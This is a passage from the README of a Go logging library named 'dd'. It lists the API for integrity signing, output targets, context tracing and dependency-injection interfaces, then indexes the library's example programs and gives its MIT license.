signer, err := dd.NewIntegritySigner(integrityCfg)
signer.Sign(message string) string
signer.SignFields(message string, fields []Field) string
signer.Verify(entry string) (*LogIntegrity, error)
signer.GetSequence() uint64
signer.ResetSequence()
signer.Stats() IntegrityStats
```

### Output Target Helpers

| Helper | Description |
|--------|-------------|
| `dd.ConsoleOutput()` | Stdout output |
| `dd.FileOutput(path)` | File output with rotation |
| `dd.CustomOutput(w)` | Custom io.Writer |

### Context Functions

```go
// Set context values
dd.WithTraceID(ctx context.Context, id string) context.Context
dd.WithSpanID(ctx context.Context, id string) context.Context
dd.WithRequestID(ctx context.Context, id string) context.Context

// Get context values
dd.GetTraceID(ctx context.Context) string
dd.GetSpanID(ctx context.Context) string
dd.GetRequestID(ctx context.Context) string
```

### Interfaces for Dependency Injection

```go
// CoreLogger - basic logging methods
type CoreLogger interface {
    Debug/Info/Warn/Error/Fatal(args ...any)
    Debugf/Infof/Warnf/Errorf/Fatalf(format string, args ...any)
    DebugWith/InfoWith/WarnWith/ErrorWith/FatalWith(msg string, fields ...Field)
    WithFields(fields ...Field) *LoggerEntry
    WithField(key string, value any) *LoggerEntry
}

// LevelLogger - adds level management
type LevelLogger interface {
    CoreLogger
    GetLevel() LogLevel
    SetLevel(level LogLevel) error
    IsLevelEnabled(level LogLevel) bool
    IsDebugEnabled() bool  // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled
}

// ConfigurableLogger - adds writer, lifecycle, and configuration methods
type ConfigurableLogger interface {
    CoreLogger
    GetLevel() LogLevel
    SetLevel(level LogLevel) error
    AddWriter(writer io.Writer) error
    RemoveWriter(writer io.Writer) error
    WriterCount() int
    Flush() error
    Close() error
    IsClosed() bool
    SetSecurityConfig(config *SecurityConfig)
    GetSecurityConfig() *SecurityConfig
    SetWriteErrorHandler(handler WriteErrorHandler)
    AddContextExtractor(extractor ContextExtractor) error
    SetContextExtractors(extractors ...ContextExtractor) error
    GetContextExtractors() []ContextExtractor
    AddHook(event HookEvent, hook Hook) error
    SetHooks(registry *HookRegistry) error
    GetHooks() *HookRegistry
    SetSampling(config *SamplingConfig)
    GetSampling() *SamplingConfig
}

// LogProvider - full interface for DI/testing (includes Print/Text/JSON debug methods)
type LogProvider interface {
    // Includes all CoreLogger, LevelLogger, ConfigurableLogger methods
    // Plus debug utilities: Print/Println/Printf, Text/Textf, JSON/JSONF
    // Plus filter goroutine monitoring: ActiveFilterGoroutines/WaitForFilterGoroutines
}

// Usage in services:
type Service struct {
    logger dd.LogProvider
}
```

---

## Examples

See the [examples](examples) directory for complete, runnable examples
(each example is a standalone package compiled by `go build ./...`):

| Example | Description |
|---------|-------------|
| [01_quick_start](examples/01_quick_start/main.go) | Basic usage in 5 minutes |
| [02_structured_logging](examples/02_structured_logging/main.go) | Type-safe fields, WithFields |
| [03_configuration](examples/03_configuration/main.go) | Config API, presets, rotation |
| [04_security](examples/04_security/main.go) | Filtering, security levels, rate limiting |
| [05_writers](examples/05_writers/main.go) | File, rotation, buffered, multi-writer |
| [06_context_hooks](examples/06_context_hooks/main.go) | Tracing, hooks (incl. OnRotate) |
| [07_convenience](examples/07_convenience/main.go) | Print family, default logger, error handling |
| [08_production](examples/08_production/main.go) | Production patterns |
| [09_advanced](examples/09_advanced/main.go) | Sampling, validation, fatal handler |
| [10_audit_integrity](examples/10_audit_integrity/main.go) | Audit, integrity, signed audit trail |
| [11_testing](examples/11_testing/main.go) | Testing with LoggerRecorder |

Run any example (no build tag required):

```bash
go run ./examples/01_quick_start
```

---

## License

MIT License - see [LICENSE](LICENSE) file for details.
